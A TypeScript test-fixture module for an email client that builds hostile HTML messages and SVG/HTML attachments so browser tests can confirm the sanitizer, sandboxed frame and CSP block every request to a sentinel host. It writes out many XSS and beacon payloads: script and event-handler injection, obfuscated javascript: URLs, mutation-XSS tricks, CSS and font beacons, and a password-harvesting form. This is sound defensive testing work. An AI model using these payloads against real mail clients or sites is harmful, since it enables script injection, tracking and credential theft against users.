/**
 * Hostile HTML. Every fixture references distinctive URLs under
 * `SENTINEL_HOST` (`sentinel.invalid`), listed in `sentinels`, so a browser
 * test can assert that rendering the message produced zero requests to the
 * sentinel host. The sanitizer, the sandboxed frame and the CSP must each
 * stop these on their own.
 */
import { SENTINEL_HOST, sentinelUrl } from '../reserved';
import { MINUTE } from '../time';
import { b64, CRLF, htmlMessage, message, stdHeaders } from './raw';
import type { FixtureOptions, MailFixture } from './types';

interface HostileSpec {
  id: string;
  description: string;
  /** Builds the HTML; `u(vector)` returns the sentinel URL for that vector and records it. */
  html: (u: (vector: string) => string) => string;
}

const SPECS: HostileSpec[] = [
  {
    id: 'script-tags',
    description: 'External and inline <script>, including type variations.',
    html: (u) =>
      `<p>Hello</p><script src="${u('script-src')}"></script><script>fetch("${u('inline-fetch')}")</script>` +
      `<script type="module">import("${u('module-import')}")</script><SCRIPT SRC=${u('uppercase')}></SCRIPT>`,
  },
  {
    id: 'event-handlers',
    description: 'Event-handler attributes on many elements.',
    html: (u) =>
      `<body onload="fetch('${u('body-onload')}')"><img src="x" onerror="fetch('${u('img-onerror')}')">` +
      `<div onmouseover="fetch('${u('div-onmouseover')}')">Hover</div>` +
      `<a href="#" onclick="fetch('${u('a-onclick')}')">Click</a>` +
      `<details open ontoggle="fetch('${u('details-ontoggle')}')"><summary>More</summary></details>` +
      `<input autofocus onfocus="fetch('${u('input-onfocus')}')"></body>`,
  },
  {
    id: 'javascript-urls',
    description:
      'javascript: URLs, obfuscated with case, entities, whitespace and control characters.',
    html: (u) =>
      `<a href="javascript:fetch('${u('plain')}')">plain</a> ` +
      `<a href="JaVaScRiPt:fetch('${u('mixed-case')}')">mixed case</a> ` +
      `<a href="&#106;&#97;vascript:fetch('${u('entities')}')">entities</a> ` +
      `<a href="java&#x09;script:fetch('${u('tab')}')">tab</a> ` +
      `<a href=" &#x0A;javascript:fetch('${u('leading-ws')}')">leading whitespace</a> ` +
      `<a href="vbscript:msgbox('${u('vbscript')}')">vbscript</a> ` +
      `<iframe src="javascript:fetch('${u('iframe-js')}')"></iframe>`,
  },
  {
    id: 'data-urls',
    description: 'data: URLs that carry HTML or SVG documents.',
    html: (u) =>
      `<a href="data:text/html;base64,${Buffer.from(`<script>fetch('${u('data-html')}')</script>`).toString('base64')}">open</a>` +
      `<img src="data:image/svg+xml;utf8,<svg xmlns='http://www.w3.org/2000/svg' onload='fetch(&quot;${u('data-svg')}&quot;)'/>">`,
  },
  {
    id: 'svg-payloads',
    description:
      'Inline SVG with onload, script, external image/use references, animate-to-javascript and foreignObject.',
    html: (u) =>
      `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('${u('svg-onload')}')"><script>fetch('${u('svg-script')}')</script>` +
      `<image href="${u('svg-image')}" width="10" height="10"/><use href="${u('svg-use')}#icon"/>` +
      `<a xlink:href="javascript:fetch('${u('svg-xlink')}')"><text y="20">link</text></a>` +
      `<animate attributeName="href" values="javascript:fetch('${u('svg-animate')}')"/>` +
      `<foreignObject><iframe src="${u('svg-foreignobject')}"></iframe></foreignObject>` +
      `<filter id="f"><feImage href="${u('svg-feimage')}"/></filter></svg>`,
  },
  {
    id: 'css-import',
    description: 'CSS @import in style elements, in several syntaxes.',
    html: (u) =>
      `<style>@import url(${u('import-url')});@import "${u('import-string')}";@IMPORT url('${u('import-upper')}');</style><p>Styled</p>`,
  },
  {
    id: 'css-url-beacons',
    description:
      'CSS url() beacons in style attributes and style elements, including escapes and image-set().',
    html: (u) =>
      `<style>body{background-image:url("${u('style-body-bg')}")} li{list-style-image:url(${u('list-style')})} ` +
      `p::after{content:url(${u('content-url')})} div{cursor:url(${u('cursor')}),auto} ` +
      `h1{background:image-set("${u('image-set')}" 1x)} h2{border-image:url(${u('border-image')}) 30 round}</style>` +
      `<div style="background:url('${u('inline-bg')}')">inline</div>` +
      `<div style="background:\\75 rl(${u('escaped-url')})">escaped</div>` +
      `<div style="width:expression(fetch('${u('expression')}'));behavior:url(${u('behavior')});-moz-binding:url(${u('moz-binding')})">legacy</div>` +
      `<ul><li>one</li></ul><h1>title</h1><h2>sub</h2>`,
  },
  {
    id: 'remote-fonts',
    description: 'Remote fonts via @font-face and external stylesheets.',
    html: (u) =>
      `<style>@font-face{font-family:Beacon;src:url(${u('font-face-woff2')}) format("woff2"),url(${u('font-face-ttf')})}body{font-family:Beacon}</style>` +
      `<link rel="stylesheet" href="${u('link-stylesheet')}"><p>Fancy font</p>`,
  },
  {
    id: 'link-hints',
    description:
      'Resource hints and icons: prefetch, preload, preconnect, dns-prefetch, icon, manifest.',
    html: (u) =>
      `<link rel="prefetch" href="${u('prefetch')}"><link rel="preload" as="image" href="${u('preload')}">` +
      `<link rel="preconnect" href="${u('preconnect')}"><link rel="dns-prefetch" href="${u('dns-prefetch')}">` +
      `<link rel="icon" href="${u('icon')}"><link rel="manifest" href="${u('manifest')}"><p>hints</p>`,
  },
  {
    id: 'forms',
    description: 'Credential-harvesting form with action, formaction and an image input.',
    html: (u) =>
      `<form action="${u('form-action')}" method="post"><p>Confirm your password to keep your account active.</p>` +
      `<input type="password" name="password"><input type="image" src="${u('input-image')}">` +
      `<button formaction="${u('formaction')}">Confirm</button></form>`,
  },
  {
    id: 'frames',
    description: 'iframe with src and srcdoc, frameset/frame, portal.',
    html: (u) =>
      `<iframe src="${u('iframe-src')}" width="1" height="1"></iframe>` +
      `<iframe srcdoc="<img src='${u('srcdoc-img')}'><script>fetch('${u('srcdoc-script')}')</script>"></iframe>` +
      `<frameset><frame src="${u('frame')}"></frameset><portal src="${u('portal')}"></portal>`,
  },
  {
    id: 'objects-embeds',
    description: 'object, embed and applet elements.',
    html: (u) =>
      `<object data="${u('object-data')}" type="text/html"></object><embed src="${u('embed-src')}">` +
      `<applet code="Beacon.class" codebase="${u('applet')}"></applet><p>plugins</p>`,
  },
  {
    id: 'meta-refresh-base',
    description: 'meta refresh redirect and a <base href> that turns relative URLs remote.',
    html: (u) =>
      `<head><meta http-equiv="refresh" content="0;url=${u('meta-refresh')}"><base href="https://${SENTINEL_HOST}/hostile-meta-refresh-base/base/"></head>` +
      `<body><img src="relative-pixel.gif"><a href="relative-link">relative</a></body>`,
  },
  {
    id: 'tracking-pixels',
    description: 'Classic 1x1 tracking pixels, hidden images and a protocol-relative URL.',
    html: (u) =>
      `<p>Our newsletter</p><img src="${u('pixel')}" width="1" height="1" alt="">` +
      `<img src="${u('hidden')}" style="display:none">` +
      `<img src="//${SENTINEL_HOST}/hostile-tracking-pixels/protocol-relative" width="1" height="1">` +
      `<img src="&#x68;ttps://${SENTINEL_HOST}/hostile-tracking-pixels/entity-scheme">`,
  },
  {
    id: 'responsive-media',
    description: 'srcset, picture/source, video poster, audio, track and legacy image attributes.',
    html: (u) =>
      `<img src="cid:none@edge.example" srcset="${u('srcset')} 2x"><picture><source srcset="${u('picture-source')}"><img src="cid:none@edge.example"></picture>` +
      `<video poster="${u('video-poster')}" src="${u('video-src')}"><track src="${u('track')}"></video><audio src="${u('audio')}"></audio>` +
      `<img dynsrc="${u('dynsrc')}" lowsrc="${u('lowsrc')}"><table background="${u('table-background')}"><tr><td>bg</td></tr></table>`,
  },
  {
    id: 'link-tricks',
    description: 'Hyperlink ping, mismatched link text and a download attribute.',
    html: (u) =>
      `<a href="https://accounts.postwick.example/" ping="${u('ping')}">Your account</a> ` +
      `<a href="${u('mismatched-text')}">https://accounts.postwick.example/secure</a> ` +
      `<a href="${u('download')}" download="invoice.pdf">invoice.pdf</a>`,
  },
  {
    id: 'mutation-xss',
    description:
      'Parser-differential (mXSS) payloads: noscript, namespace confusion, comment tricks, template.',
    html: (u) =>
      `<noscript><p title="</noscript><img src=x onerror=fetch('${u('noscript')}')>"></noscript>` +
      `<math><mtext><table><mglyph><style><img src="${u('math-style')}" onerror="fetch('${u('math-onerror')}')"></style></mglyph></table></mtext></math>` +
      `<!--><img src="${u('comment')}">-->` +
      `<template><img src="${u('template')}"></template>` +
      `<svg><style><img src="${u('svg-style')}"></style></svg>`,
  },
];

/** One hostile HTML body with the sentinel URLs it references (as written in `html`). */
export interface HostileHtmlSample {
  /** Fixture id, e.g. `hostile-script-tags`. */
  id: string;
  description: string;
  /** The complete HTML document placed in the message. */
  html: string;
  sentinels: string[];
}

/** The hostile HTML bodies on their own, in fixture order (the message ids match `hostileHtmlFixtures`). */
export function hostileHtmlSamples(): HostileHtmlSample[] {
  return SPECS.map((spec) => {
    const id = `hostile-${spec.id}`;
    const sentinels: string[] = [];
    const u = (vector: string) => {
      const url = sentinelUrl(id, vector);
      sentinels.push(url);
      return url;
    };
    const html = `<!doctype html><html>${spec.html(u)}</html>`;
    if (html.includes(`https://${SENTINEL_HOST}/${id}/`) === false && sentinels.length === 0) {
      throw new Error(`hostile fixture ${id} references no sentinel`);
    }
    // Sentinels written literally (protocol-relative, base href, entity-encoded) are recorded too.
    for (const m of html.matchAll(
      new RegExp(`//${SENTINEL_HOST.replace('.', '\\.')}/[^"'<>\\s)]*`, 'g'),
    )) {
      const url = `https:${m[0]}`;
      if (!sentinels.includes(url)) sentinels.push(url);
    }
    return { id, description: spec.description, html, sentinels };
  });
}

export function hostileHtmlFixtures({ now }: FixtureOptions): MailFixture[] {
  const out: MailFixture[] = [];
  const samples = hostileHtmlSamples();
  SPECS.forEach((spec, i) => {
    const { id, html, sentinels } = samples[i] as HostileHtmlSample;
    out.push({
      id,
      description: spec.description,
      tags: ['hostile-html'],
      raw: htmlMessage(
        stdHeaders({
          id,
          subject: `Hostile HTML: ${spec.id}`,
          date: now - (i + 1) * 23 * MINUTE,
          from: 'Hostile Fixture <hostile@attacker.invalid>',
        }),
        `Plain-text alternative for ${id}. Nothing here should ever be fetched.`,
        html,
        `hostile-${i}`,
      ),
      receivedAt: now - (i + 1) * 23 * MINUTE + 15_000,
      sentinels,
    });
  });

  // Hostile active content in attachments rather than the body.
  const svgId = 'hostile-svg-attachment';
  const svgUrl = sentinelUrl(svgId, 'svg-attachment');
  const htmlUrl = sentinelUrl(svgId, 'html-attachment');
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('${svgUrl}')"><image href="${svgUrl}"/><script>fetch('${svgUrl}')</script></svg>`;
  out.push({
    id: svgId,
    description:
      'SVG and HTML attachments with active content. Never preview, never render inline.',
    tags: ['hostile-html', 'attachment'],
    raw: message(
      [
        ...stdHeaders({
          id: svgId,
          subject: 'Hostile attachments',
          date: now - 9 * MINUTE,
          from: 'Hostile Fixture <hostile@attacker.invalid>',
        }),
        'MIME-Version: 1.0',
        'Content-Type: multipart/mixed; boundary="hs"',
      ],
      `--hs${CRLF}Content-Type: text/plain; charset=utf-8${CRLF}${CRLF}Two attachments with active content.${CRLF}`,
      `--hs${CRLF}Content-Type: image/svg+xml; name="chart.svg"${CRLF}Content-Disposition: inline; filename="chart.svg"${CRLF}Content-ID: <chart-svg@attacker.invalid>${CRLF}Content-Transfer-Encoding: base64${CRLF}${CRLF}${b64(svg)}${CRLF}`,
      `--hs${CRLF}Content-Type: text/html; name="statement.html"${CRLF}Content-Disposition: attachment; filename="statement.html"${CRLF}Content-Transfer-Encoding: base64${CRLF}${CRLF}${b64(`<script>fetch('${htmlUrl}')</script><img src="${htmlUrl}">`)}${CRLF}`,
      `--hs--${CRLF}`,
    ),
    receivedAt: now - 9 * MINUTE + 15_000,
    sentinels: [svgUrl, htmlUrl],
  });
  return out;
}
